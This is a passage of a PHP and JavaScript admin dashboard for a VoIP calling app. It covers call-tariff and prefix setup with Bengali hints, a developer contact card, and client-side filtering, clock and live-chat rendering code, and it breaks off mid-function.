                <div><strong>কল ট্যারিফ / মিনিট রেট সেটআপ:</strong> আপনার SIP প্রোভাইডার অনুযায়ী কোন নাম্বার/প্রিফিক্সে (যেমন <code>88017</code>, <code>88096</code>, <code>91</code>, <code>966</code>) কল দিলে প্রতি মিনিটে কত টাকা কাটবে তা এখানে সেট করুন। <code>SIP Domain</code>-এ <code>*</code> দিলে সব প্রোভাইডারের জন্য প্রযোজ্য হবে, অথবা নির্দিষ্ট ডোমেইন (যেমন <code>sip.provider.com</code>) দিলে শুধু ওই প্রোভাইডারের ইউজাররা ওই রেট দেখবে। ইউজার ডায়ালপ্যাডে নাম্বার টাইপ করলেই <b>লাইভ কল রেট ও ব্যালেন্স দিয়ে আনুমানিক কত মিনিট কথা বলা যাবে</b> তা দেখাবে।</div>
            </div>

            <div class="grid-2">
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--indigo);"><?= icon_svg('globe', 20) ?></span>
                            <div>
                                <h2>Add Call Tariff Prefix</h2>
                                <small>Longest prefix match auto-selects provider rate</small>
                            </div>
                        </div>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_call_tariff">
                        <input type="hidden" name="tariff_id" value="0">
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>SIP Provider Domain (* = All)</label>
                                <input type="text" name="sip_domain" value="*" placeholder="* or sip.example.com" class="mono">
                            </div>
                            <div>
                                <label>Dial Prefix * (no +)</label>
                                <input type="text" name="prefix" placeholder="e.g. 88017 or 966" class="mono" required>
                            </div>
                        </div>
                        <label>Destination / Operator Name *</label>
                        <input type="text" name="destination" placeholder="e.g. Bangladesh Grameenphone" required>
                        <div style="display:grid; grid-template-columns:1fr 1fr 1fr; gap:10px;">
                            <div>
                                <label>Rate / Min *</label>
                                <input type="number" step="0.0001" min="0" name="rate_per_min" placeholder="0.40" required>
                            </div>
                            <div>
                                <label>Currency</label>
                                <input type="text" name="currency" value="BDT" placeholder="BDT / USD">
                            </div>
                            <div>
                                <label>Pulse (sec)</label>
                                <input type="number" min="1" max="3600" name="billing_pulse_sec" value="1">
                            </div>
                        </div>
                        <label>Notes (Optional)</label>
                        <input type="text" name="notes" placeholder="e.g. VAT included / CLI route">
                        <label style="display:flex; align-items:center; gap:7px; margin:6px 0 10px;">
                            <input type="checkbox" name="is_enabled" value="1" checked style="width:auto; margin:0;">
                            <span>Enabled (Visible in user apps)</span>
                        </label>
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('check', 15) ?> Add Tariff Rate</button>
                    </form>

                    <hr style="border:none; border-top:1px solid var(--border); margin:16px 0;">
                    <form method="post" style="display:flex; gap:8px; flex-wrap:wrap; align-items:flex-end;">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="seed_default_tariffs">
                        <div style="flex:1; min-width:130px;">
                            <label>Quick-Load Starter Template Domain</label>
                            <input type="text" name="seed_domain" value="*" placeholder="* or sip.domain.com" class="mono" style="margin:0;">
                        </div>
                        <div style="width:86px;">
                            <label>Currency</label>
                            <input type="text" name="seed_currency" value="BDT" style="margin:0;">
                        </div>
                        <button class="btn btn-soft btn-sm" type="submit" style="height:40px;">Load BD + Intl Template</button>
                    </form>
                    <div class="bn-hint">এটি শুধু এডিটযোগ্য রেফারেন্স প্রিফিক্স টেমপ্লেট লোড করবে; পরে আপনার SIP প্রোভাইডারের আসল রেট বসিয়ে নিন।</div>

                    <details style="margin-top:12px;">
                        <summary style="cursor:pointer; font-weight:700; font-size:12.5px; color:var(--blue);">Bulk CSV Import (prefix,destination,rate,pulse)</summary>
                        <form method="post" style="margin-top:8px;">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="bulk_import_tariffs">
                            <div style="display:grid; grid-template-columns:1fr 90px; gap:8px;">
                                <input type="text" name="bulk_domain" value="*" placeholder="* or sip.domain.com" class="mono">
                                <input type="text" name="bulk_currency" value="BDT">
                            </div>
                            <textarea name="bulk_csv" placeholder="88017,BD GP,0.40,1&#10;88018,BD Robi,0.40,1&#10;91,India,1.20,60" style="min-height:80px;" class="mono"></textarea>
                            <button class="btn btn-outline btn-sm" type="submit">Import CSV Lines</button>
                        </form>
                    </details>
                </div>

                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('list', 20) ?></span>
                            <div>
                                <h2>Active Provider Tariffs (<?= count($callTariffsList) ?>)</h2>
                                <small>Synced automatically to user dialpad &amp; rate sheet</small>
                            </div>
                        </div>
                    </div>
                    <input type="text" id="tariffSearchInput" placeholder="Search prefix, destination, or SIP domain..." oninput="filterAdminTariffs()">
                    <div style="max-height:490px; overflow-y:auto; display:flex; flex-direction:column; gap:7px;" id="adminTariffList">
                        <?php if (empty($callTariffsList)): ?>
                            <div style="text-align:center; padding:24px; color:var(--muted); font-size:13px;">No tariffs configured yet. Add a prefix or tap "Load BD + Intl Template".</div>
                        <?php else: foreach ($callTariffsList as $tf):
                            $tfSearch = strtolower($tf['prefix'] . ' ' . $tf['destination'] . ' ' . $tf['sip_domain'] . ' ' . $tf['currency']);
                        ?>
                            <div class="admin-tf-row" data-tf-search="<?= h($tfSearch) ?>" style="display:flex; justify-content:space-between; align-items:center; gap:8px; padding:9px 11px; border:1px solid var(--border); border-radius:11px; background:var(--surface-soft);">
                                <div style="min-width:0; flex:1;">
                                    <div style="font-weight:800; font-size:13px; display:flex; align-items:center; gap:6px; flex-wrap:wrap;">
                                        <span class="pill pill-indigo mono" style="font-size:11px;">+<?= h((string)$tf['prefix']) ?></span>
                                        <span><?= h((string)$tf['destination']) ?></span>
                                    </div>
                                    <div style="font-size:11px; color:var(--muted); margin-top:2px;">
                                        Domain: <span class="mono"><?= h((string)$tf['sip_domain']) ?></span> • Pulse: <?= (int)$tf['billing_pulse_sec'] ?>s
                                        <?php if (!empty($tf['notes'])): ?> • <?= h((string)$tf['notes']) ?><?php endif; ?>
                                    </div>
                                </div>
                                <div style="text-align:right; flex-shrink:0;">
                                    <div style="font-weight:900; font-size:13.5px; color:var(--emerald);"><?= rtrim(rtrim(number_format((float)$tf['rate_per_min'], 4, '.', ''), '0'), '.') ?> <?= h((string)$tf['currency']) ?>/m</div>
                                    <form method="post" style="margin:3px 0 0;" onsubmit="return confirm('Delete prefix +<?= h((string)$tf['prefix']) ?>?');">
                                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                        <input type="hidden" name="act" value="delete_call_tariff">
                                        <input type="hidden" name="tariff_id" value="<?= (int)$tf['id'] ?>">
                                        <button type="submit" class="btn btn-outline btn-sm" style="padding:2px 7px; font-size:10.5px; color:var(--crimson);"><?= icon_svg('trash', 11) ?></button>
                                    </form>
                                </div>
                            </div>
                        <?php endforeach; endif; ?>
                    </div>
                </div>
            </div>
            <script>
            function filterAdminTariffs() {
                var q = (document.getElementById('tariffSearchInput').value || '').toLowerCase().trim();
                document.querySelectorAll('#adminTariffList .admin-tf-row').forEach(function (el) {
                    el.style.display = (!q || (el.getAttribute('data-tf-search') || '').indexOf(q) !== -1) ? 'flex' : 'none';
                });
            }
            </script>
        </section>

        <!-- Developer & About Card (Exact 3x3 Icon-Badge Tile Grid!) -->
        <section id="developer" class="module-sec hidden" data-sec="developer" data-title="Developer &amp; About">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cobalt);"><?= icon_svg('user', 16) ?></span>
                    <span>Developer &amp; About</span>
                </h2>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>ডেভেলপার ও যোগাযোগ সেকশন:</strong> ইউজার অ্যাপের সেটিংসের ভেতরে থাকা <b>About Developer</b> কার্ডে মোবাইল কল, আইপি কল, ইমেইল, জিমেইল, ফেসবুক, মেসেঞ্জার ও টেলিগ্রাম বাটনগুলোর কোনটি দেখাবে আর কোনটি লুকানো থাকবে তা এখান থেকে চালু/বন্ধ করুন।</div>
            </div>

            <div class="card">
                <div style="display:flex; align-items:center; gap:16px; padding-bottom:16px; border-bottom:1px solid var(--border); margin-bottom:16px;">
                    <img src="developer_abdus_salam.png" alt="Abdus Salam" style="width:68px; height:68px; border-radius:50%; object-fit:cover; border:2px solid var(--blue);">
                    <div>
                        <div style="font-size:20px; font-weight:800;">Abdus Salam</div>
                        <div style="font-size:13.5px; font-weight:600; color:var(--blue); margin-top:2px;">App Developer • Salam Caller</div>
                    </div>
                </div>

                <div class="dev-grid-3x3">
                    <a class="dev-tile" href="tel:01620230864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">Mobile Call</span>
                        <span class="dev-tile-sub">01620230864</span>
                    </a>
                    <a class="dev-tile" href="tel:09696590864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">IP Call 1</span>
                        <span class="dev-tile-sub">09696590864</span>
                    </a>
                    <a class="dev-tile" href="tel:09649230864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">IP Call 2</span>
                        <span class="dev-tile-sub">09649230864</span>
                    </a>

                    <a class="dev-tile" href="mailto:info@salam864.shop">
                        <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('mail', 20) ?></span>
                        <span class="dev-tile-title">Mail</span>
                        <span class="dev-tile-sub">info@salam864.shop</span>
                    </a>
                    <a class="dev-tile" href="mailto:salam230864@gmail.com">
                        <span class="icon-badge" style="--c: var(--gmail);"><?= icon_svg('mail', 20) ?></span>
                        <span class="dev-tile-title">Gmail</span>
                        <span class="dev-tile-sub">salam230864@gmail.com</span>
                    </a>
                    <a class="dev-tile" href="https://www.facebook.com/Salam.864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--fb);"><?= icon_svg('facebook', 20) ?></span>
                        <span class="dev-tile-title">Facebook</span>
                        <span class="dev-tile-sub">Salam.864</span>
                    </a>

                    <a class="dev-tile" href="https://m.me/Salam.864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--msgr);"><?= icon_svg('message', 20) ?></span>
                        <span class="dev-tile-title">Messenger</span>
                        <span class="dev-tile-sub">m.me/Salam.864</span>
                    </a>
                    <a class="dev-tile" href="https://t.me/Darkbd4004" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('megaphone', 20) ?></span>
                        <span class="dev-tile-title">Telegram Channel</span>
                        <span class="dev-tile-sub">@Darkbd4004</span>
                    </a>
                    <a class="dev-tile" href="https://t.me/Salam230864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('send', 20) ?></span>
                        <span class="dev-tile-title">Telegram ID</span>
                        <span class="dev-tile-sub">@Salam230864</span>
                    </a>
                </div>
            </div>
        </section>

    <?php endif; ?>
</main>

<?php if ($isAuthed): ?>
<script>
var CURRENT_ACTIVE_CHAT_DEVICE = <?= json_encode($activeChatDevice, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>;
var LAST_CHAT_RENDER_SIG = '';
var CSRF_TOKEN = <?= json_encode($token) ?>;
var LAST_KNOWN_MAX_SERIAL = <?= (int)$maxDeviceSerial ?>;
var INITIAL_BELL_COUNT = <?= (int)($newDevicesCount + $totalUnreadChat) ?>;
var CURRENT_DAILY_FILTER = 'all';
var CURRENT_SIP_FILTER = 'all';
var CURRENT_PERM_FILTER = 'all';
var CURRENT_DEV_FILTER = 'all';

(function () {
    var topBellB = document.getElementById('topBellBadge');
    if (topBellB && INITIAL_BELL_COUNT > 0) {
        topBellB.textContent = INITIAL_BELL_COUNT;
        topBellB.classList.remove('hidden');
    }
})();

function selectModule(mod) {
    if (!mod || mod === 'all') mod = 'home';
    var targetSec = document.querySelector('.module-sec[data-sec="' + mod + '"]');
    if (!targetSec) mod = 'home';

    document.querySelectorAll('.module-sec').forEach(function (sec) {
        var name = sec.getAttribute('data-sec');
        sec.classList.toggle('hidden', name !== mod);
    });

    var backBar = document.getElementById('moduleBackBar');
    var heading = document.getElementById('activeModuleHeading');
    if (backBar) {
        backBar.classList.toggle('hidden', mod === 'home');
    }
    if (heading && mod !== 'home' && targetSec) {
        heading.textContent = targetSec.getAttribute('data-title') || mod.toUpperCase();
    }
    document.querySelectorAll('.quick-dock-chip').forEach(function (chip) {
        chip.classList.toggle('active', chip.getAttribute('data-quick-mod') === mod);
    });

    try {
        localStorage.setItem('salam_admin_module_v4', mod === 'livechat' ? 'home' : mod);
    } catch (e) {}
    window.scrollTo({ top: 0, behavior: 'smooth' });
}

function filterLauncherGrid() {
    var el = document.getElementById('globalHubSearch');
    var q = el ? (el.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#launcherGrid .launcher-card').forEach(function (card) {
        var hay = (card.getAttribute('data-search') || '') + ' ' + (card.textContent || '').toLowerCase();
        card.classList.toggle('hidden', q !== '' && hay.indexOf(q) === -1);
    });
}

function setDailyDatePreset(val, btn) {
    CURRENT_DAILY_FILTER = val || 'all';
    var picker = document.getElementById('dailyDatePicker');
    if (picker) {
        picker.value = (val && val !== 'all' && val !== 'new_only') ? val : '';
    }
    var parent = btn && btn.parentElement;
    if (parent) {
        parent.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
        btn.classList.add('active');
    }
    filterDailyCards();
}
function onDailyDatePickerChange() {
    var picker = document.getElementById('dailyDatePicker');
    CURRENT_DAILY_FILTER = (picker && picker.value) ? picker.value : 'all';
    document.querySelectorAll('#daily .seg-group .seg-btn').forEach(function (b) { b.classList.remove('active'); });
    filterDailyCards();
}
function filterDailyCards() {
    var qEl = document.getElementById('dailySearchInput');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#dailyTimelineContainer .daily-date-group').forEach(function (grp) {
        var visibleInGroup = 0;
        grp.querySelectorAll('.daily-item-card').forEach(function (card) {
            var dt = card.getAttribute('data-date') || '';
            var isNew = card.getAttribute('data-is-new') === '1';
            var hay = card.getAttribute('data-search') || '';
            var okDate = true;
            if (CURRENT_DAILY_FILTER === 'new_only') {
                okDate = isNew;
            } else if (CURRENT_DAILY_FILTER && CURRENT_DAILY_FILTER !== 'all') {
                okDate = (dt === CURRENT_DAILY_FILTER);
            }
            var okSearch = !q || hay.indexOf(q) !== -1;
            var show = okDate && okSearch;
            card.classList.toggle('hidden', !show);
            if (show) visibleInGroup++;
        });
        grp.classList.toggle('hidden', visibleInGroup === 0);
    });
}

function setSipFilter(mode, btn) {
    CURRENT_SIP_FILTER = mode || 'all';
    var parent = btn && btn.parentElement;
    if (parent) {
        parent.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
        btn.classList.add('active');
    }
    filterSipCards();
}
function filterSipCards() {
    var qEl = document.getElementById('sipCardsSearch');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#sipCardsContainer .sip-login-card').forEach(function (card) {
        var isAct = card.getAttribute('data-active') === '1';
        var isOn = card.getAttribute('data-online') === '1';
        var hay = card.getAttribute('data-search') || '';
        var okMode = (CURRENT_SIP_FILTER === 'all') || (CURRENT_SIP_FILTER === 'active' && isAct) || (CURRENT_SIP_FILTER === 'online' && isOn);
        var okSearch = !q || hay.indexOf(q) !== -1;
        card.classList.toggle('hidden', !(okMode && okSearch));
    });
}

function setPermFilter(mode, btn) {
    CURRENT_PERM_FILTER = mode || 'all';
    var parent = btn && btn.parentElement;
    if (parent) {
        parent.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
        btn.classList.add('active');
    }
    filterPermCards();
}
function filterPermCards() {
    var qEl = document.getElementById('permSearchInput');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#permCardsContainer .perm-device-card').forEach(function (card) {
        var isNew = card.getAttribute('data-is-new') === '1';
        var granted = parseInt(card.getAttribute('data-granted') || '0', 10);
        var hay = card.getAttribute('data-search') || '';
        var okMode = (CURRENT_PERM_FILTER === 'all') || (CURRENT_PERM_FILTER === 'new' && isNew) || (CURRENT_PERM_FILTER === 'full' && granted >= 4);
        var okSearch = !q || hay.indexOf(q) !== -1;
        card.classList.toggle('hidden', !(okMode && okSearch));
    });
}

function markNewDevicesSeen(btn) {
    if (btn) btn.disabled = true;
    var fd = new FormData();
    fd.append('csrf_token', CSRF_TOKEN);
    fd.append('act', 'mark_devices_seen');
    fd.append('ajax', '1');
    fetch('admin.php', { method: 'POST', body: fd, credentials: 'same-origin' })
        .then(function (r) { return r.json(); })
        .then(function (res) {
            if (res && res.ok) {
                var dailyBadge = document.getElementById('badgeDailyNew');
                var topBellBadge = document.getElementById('topBellBadge');
                var homeAlertBtn = document.getElementById('homeNewDevAlertBtn');
                var pill = document.getElementById('dailyNewBadgePill');
                if (dailyBadge) {
                    dailyBadge.classList.remove('pulse');
                    dailyBadge.classList.add('badge-blue');
                    dailyBadge.textContent = document.getElementById('kpiTodayActiveSub') ? document.getElementById('kpiTodayActiveSub').textContent : '0';
                }
                if (topBellBadge) topBellBadge.classList.add('hidden');
                if (homeAlertBtn) homeAlertBtn.classList.add('hidden');
                if (btn) btn.classList.add('hidden');
                if (pill) {
                    pill.className = 'pill pill-blue';
                    pill.textContent = 'All Caught Up';
                }
                showCopyToast('All new devices marked as seen!');
            }
        })
        .catch(function () {
            if (btn) btn.disabled = false;
        });
}

function updateBroadcastPreview() {
    var tEl = document.getElementById('notifTitleInput');
    var mEl = document.getElementById('notifMsgInput');
    var uEl = document.getElementById('notifUrlInput');
    var pT = document.getElementById('previewNotifTitle');
    var pB = document.getElementById('previewNotifBody');
    var pU = document.getElementById('previewNotifUrl');
    var pWrap = document.getElementById('previewNotifLinkWrap');
    if (pT && tEl) pT.textContent = (tEl.value || '').trim() || 'Admin Announcement Title';
    if (pB && mEl) pB.textContent = (mEl.value || '').trim() || 'Type your message on the left to preview how it renders beautifully on user devices.';
    var urlVal = uEl ? (uEl.value || '').trim() : '';
    if (pU) pU.textContent = urlVal;
    if (pWrap) pWrap.classList.toggle('hidden', urlVal === '');
}

function applyBroadcastPreset(title, msg, url) {
    var tEl = document.getElementById('notifTitleInput');
    var mEl = document.getElementById('notifMsgInput');
    var uEl = document.getElementById('notifUrlInput');
    if (tEl) tEl.value = title || '';
    if (mEl) mEl.value = msg || '';
    if (uEl) uEl.value = url || '';
    updateBroadcastPreview();
}

function setSectionView(section, mode) {
    var gridEl = document.getElementById(section + 'GridView');
    var tableEl = document.getElementById(section + 'TableView');
    var gridBtn = document.getElementById((section === 'devices' ? 'dev' : 'rep') + 'ViewGridBtn');
    var tableBtn = document.getElementById((section === 'devices' ? 'dev' : 'rep') + 'ViewTableBtn');
    if (!gridEl || !tableEl) return;
    var showGrid = mode !== 'table';
    gridEl.classList.toggle('hidden', !showGrid);
    tableEl.classList.toggle('hidden', showGrid);
    if (gridBtn) gridBtn.classList.toggle('active', showGrid);
    if (tableBtn) tableBtn.classList.toggle('active', !showGrid);
    try { localStorage.setItem('salam_view_' + section, showGrid ? 'grid' : 'table'); } catch (e) {}
}

function filterDevices(mode, btn) {
    if (typeof mode === 'string') {
        CURRENT_DEV_FILTER = mode;
    }
    var parent = btn && btn.parentElement;
    if (parent) {
        parent.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
        btn.classList.add('active');
    }
    var qEl = document.getElementById('devicesSearchInput');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#devicesGridView .device-card, #devicesTableView tbody tr').forEach(function (el) {
        var status = (el.getAttribute('data-device-status') || '').split(' ');
        var hay = el.getAttribute('data-search') || '';
        var okStatus = (CURRENT_DEV_FILTER === 'all') || status.indexOf(CURRENT_DEV_FILTER) !== -1;
        var okSearch = !q || hay.indexOf(q) !== -1;
        el.classList.toggle('hidden', !(okStatus && okSearch));
    });
}

var CURRENT_FC_CAT = 'all';
function setFcCategory(cat, btn) {
    CURRENT_FC_CAT = cat || 'all';
    document.querySelectorAll('#fcCatTabs .fc-cat-btn').forEach(function (b) { b.classList.remove('active'); });
    if (btn) btn.classList.add('active');
    filterFeatureControls();
}
function filterFeatureControls() {
    var qEl = document.getElementById('fcSearchInput');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#fcCardsGrid .fc-card').forEach(function (card) {
        var cat = card.getAttribute('data-fc-cat') || '';
        var hay = card.getAttribute('data-fc-search') || '';
        var okCat = (CURRENT_FC_CAT === 'all') || (cat === CURRENT_FC_CAT);
        var okSearch = !q || (hay.indexOf(q) !== -1);
        card.classList.toggle('hidden', !(okCat && okSearch));
    });
}
function refreshFcCardState(card) {
    if (!card) return;
    var en = card.querySelector('.fc-enable-chk');
    var mt = card.querySelector('.fc-maint-chk');
    var dl = card.querySelector('.fc-del-chk');
    var pill = card.querySelector('.fc-state-pill');
    var isDel = dl ? !!dl.checked : false;
    if (isDel && en) en.checked = false;
    var isOn = en ? !!en.checked : true;
    var isM = mt ? !!mt.checked : false;
    card.classList.remove('fc-live', 'fc-maint', 'fc-hidden');
    card.classList.add((isDel || !isOn) ? 'fc-hidden' : (isM ? 'fc-maint' : 'fc-live'));
    if (pill) {
        pill.className = 'pill fc-state-pill ' + (isDel ? 'pill-red' : (!isOn ? 'pill-gray' : (isM ? 'pill-amber' : 'pill-green')));
        pill.textContent = isDel ? 'DELETED' : (!isOn ? 'HIDDEN' : (isM ? 'MAINT' : 'VISIBLE'));
    }
}
function onFcSwitchChange(el) {
    if (!el) return;
    var card = el.closest('.fc-card');
    if (card && el.classList.contains('fc-enable-chk') && el.checked) {
        var dl = card.querySelector('.fc-del-chk');
        if (dl) dl.checked = false;
    }
    refreshFcCardState(card);
}
function bulkToggleFeatures(enableVal, maintVal, delVal) {
    if (delVal !== undefined && delVal !== null) {
        document.querySelectorAll('.fc-del-chk').forEach(function (cb) { cb.checked = !!delVal; });
    }
    if (enableVal !== null) {
        document.querySelectorAll('.fc-enable-chk').forEach(function (cb) { cb.checked = !!enableVal; });
    }
    if (maintVal !== null) {
        document.querySelectorAll('.fc-maint-chk').forEach(function (cb) { cb.checked = !!maintVal; });
    }
    document.querySelectorAll('#fcCardsGrid .fc-card').forEach(refreshFcCardState);
}

function openLiveChatWithDevice(deviceId) {
    selectModule('livechat');
    selectChatThread(deviceId);
}

function copyText(value, btn) {
    copyValueWithToast(value, 'Value', btn);
}

function toggleTokenVisibility(btn) {
    var input = document.getElementById('tgTokenInput');
    if (!input) return;
    var hidden = input.type === 'password';
    input.type = hidden ? 'text' : 'password';
    btn.textContent = hidden ? 'Hide' : 'Show';
}

function setOffsetTime(inputId, minutes) {
    var el = document.getElementById(inputId);
    if (!el) return;
    var d = new Date(Date.now() + minutes * 60000);
    var p = function (n) { return n < 10 ? '0' + n : '' + n; };
    el.value = d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + 'T' + p(d.getHours()) + ':' + p(d.getMinutes());
}

function pad2(n) { return n < 10 ? '0' + n : '' + n; }
function formatDurationSecJs(sec) {
    var s = Math.max(0, Math.floor(sec));
    var d = Math.floor(s / 86400);
    var h = Math.floor((s % 86400) / 3600);
    var m = Math.floor((s % 3600) / 60);
    var r = s % 60;
    if (d > 0) return d + 'd ' + h + 'h ' + m + 'm ' + r + 's';
    if (h > 0) return h + 'h ' + m + 'm ' + r + 's';
    if (m > 0) return m + 'm ' + r + 's';
    return r + 's';
}
function formatTzNowJs(tz) {
    try {
        return new Date().toLocaleString('en-GB', {
            timeZone: tz || 'Asia/Dhaka',
            day: '2-digit',
            month: 'short',
            year: 'numeric',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit',
            hour12: true
        });
    } catch (e) {
        return new Date().toLocaleString();
    }
}
function updateLiveClocks() {
    var d = new Date();
    var clk = document.querySelector('#headerClock span');
    if (clk) {
        clk.textContent = 'BD: ' + formatTzNowJs('Asia/Dhaka') + ' BST';
    }
    var nowSec = Math.floor(d.getTime() / 1000);
    document.querySelectorAll('[data-live-duration]').forEach(function (el) {
        var st = parseInt(el.getAttribute('data-live-duration') || '0', 10);
        if (st > 0) {
            el.textContent = formatDurationSecJs(Math.max(1, nowSec - st));
        }
    });
    document.querySelectorAll('[data-live-tz]').forEach(function (el) {
        var tz = el.getAttribute('data-live-tz') || '';
        if (tz && tz.indexOf('/') !== -1) {
            el.textContent = tz + ' • ' + formatTzNowJs(tz);
        }
    });
    document.querySelectorAll('[data-countdown-ts]').forEach(function (box) {
        var ts = parseInt(box.getAttribute('data-countdown-ts') || '0', 10);
        var rem = Math.max(0, ts - nowSec);
        box.querySelector('.cd-d').textContent = pad2(Math.floor(rem / 86400));
        box.querySelector('.cd-h').textContent = pad2(Math.floor((rem % 86400) / 3600));
        box.querySelector('.cd-m').textContent = pad2(Math.floor((rem % 3600) / 60));
        box.querySelector('.cd-s').textContent = pad2(rem % 60);
    });
}
updateLiveClocks();
setInterval(updateLiveClocks, 1000);

var desktopModeEnabled = false;
function applyDesktopMode() {
    document.body.classList.toggle('desktop-mode', desktopModeEnabled);
    var btn = document.getElementById('desktopModeToggle');
    if (btn) btn.textContent = 'Desktop: ' + (desktopModeEnabled ? 'ON' : 'OFF');
}
function toggleDesktopMode() {
    desktopModeEnabled = !desktopModeEnabled;
    try { localStorage.setItem('salam_desktop_mode_v4', desktopModeEnabled ? '1' : '0'); } catch (e) {}
    applyDesktopMode();
}
try {
    desktopModeEnabled = localStorage.getItem('salam_desktop_mode_v4') === '1';
} catch (e) { desktopModeEnabled = false; }
applyDesktopMode();

var autoRefreshEnabled = true;
try {
    if (localStorage.getItem('salam_auto_refresh') === '0') autoRefreshEnabled = false;
    setSectionView('devices', localStorage.getItem('salam_view_devices') || 'grid');
    var savedMod = localStorage.getItem('salam_admin_module_v4') || 'home';
    var hashMod = (window.location.hash || '').replace(/^#/, '');
    if (window.location.search.indexOf('chat_device=') !== -1 || hashMod === 'livechat') {
        if (window.history && window.history.replaceState) {
            window.history.replaceState(null, '', 'admin.php');
        }
        savedMod = 'home';
    } else if (hashMod && hashMod !== 'livechat' && document.querySelector('.module-sec[data-sec="' + hashMod + '"]')) {
        savedMod = hashMod;
    }
    if (savedMod === 'livechat') savedMod = 'home';
    selectModule(savedMod);
} catch (e) { selectModule('home'); }

function filterChatThreads() {
    var q = (document.getElementById('chatUserSearch').value || '').toLowerCase().trim();
    document.querySelectorAll('#chatThreadList .chat-thread-item').forEach(function (el) {
        var hay = el.getAttribute('data-search') || '';
        el.style.display = (!q || hay.indexOf(q) !== -1) ? '' : 'none';
    });
}

var chatStreamEl = document.getElementById('adminChatStream');
if (chatStreamEl) {
    chatStreamEl.scrollTop = chatStreamEl.scrollHeight;
}

function escapeHtmlSafe(str) {
    var div = document.createElement('div');
    div.textContent = str || '';
    return div.innerHTML;
}

function renderChatMessages(messages, targetDev) {
    var stream = document.getElementById('adminChatStream');
    if (!stream) return;
    var sig = targetDev + ':' + (messages ? messages.length : 0) + ':' + (messages && messages.length ? messages[messages.length - 1].id : 0);
    if (sig === LAST_CHAT_RENDER_SIG) return;
    var nearBottom = (stream.scrollHeight - stream.scrollTop - stream.clientHeight) < 90;
    LAST_CHAT_RENDER_SIG = sig;

    var clearForm = document.getElementById('chatClearForm');
    if (clearForm) clearForm.style.display = (messages && messages.length > 0) ? '' : 'none';

    if (!messages || messages.length === 0) {
        stream.innerHTML = '<div style="margin:auto; text-align:center; color:var(--muted); font-size:13px;">No messages with this user yet. Private messages go only to this device.</div>';
        return;
    }

    var html = '';
    messages.forEach(function (cm) {
        var isUser = cm.sender_role === 'user';
        var isImg = cm.has_file && cm.file_mime && cm.file_mime.indexOf('image/') === 0;
        var dt = cm.created_at ? new Date(cm.created_at * 1000).toLocaleString(undefined, { day: '2-digit', month: 'short', hour: '2-digit', minute: '2-digit' }) : '';
        html += '<div class="chat-bubble-row ' + (isUser ? 'user' : 'admin') + '">';
        html += '<div class="chat-bubble ' + (isUser ? 'user' : 'admin') + '">';
        if (cm.message_text) {
            html += '<div>' + escapeHtmlSafe(cm.message_text).replace(/\n/g, '<br>') + '</div>';
        }
        if (cm.has_file) {
            if (isImg) {
                html += '<a href="' + escapeHtmlSafe(cm.file_url) + '" target="_blank" style="display:block; margin-top:6px;"><img src="' + escapeHtmlSafe(cm.file_url) + '" alt="' + escapeHtmlSafe(cm.file_name) + '" style="max-width:220px; max-height:180px; border-radius:10px; display:block;"></a>';
            }
            var kb = Math.max(1, Math.round((cm.file_size || 0) / 1024));
            html += '<a class="chat-att-chip" href="' + escapeHtmlSafe(cm.file_url) + '&amp;download=1" target="_blank"><span>📎 ' + escapeHtmlSafe(cm.file_name) + '</span><span style="opacity:0.8;">(' + kb + ' KB)</span></a>';
        }
        html += '</div>';
        html += '<div style="font-size:10.5px; color:var(--muted); margin-top:3px; padding:0 4px;">' + escapeHtmlSafe(isUser ? (cm.sender_label || 'User') : 'Admin Reply') + ' • ' + escapeHtmlSafe(dt) + '</div>';
        html += '</div>';
    });
    stream.innerHTML = html;
    if (nearBottom || true) {
        stream.scrollTop = stream.scrollHeight;
    }
}

function selectChatThread(deviceId) {
    if (!deviceId) return false;
    CURRENT_ACTIVE_CHAT_DEVICE = deviceId;
    LAST_CHAT_RENDER_SIG = '';
    var replyDev = document.getElementById('replyChatDeviceId');
    var clearDev = document.getElementById('clearChatDeviceId');
    if (replyDev) replyDev.value = deviceId;
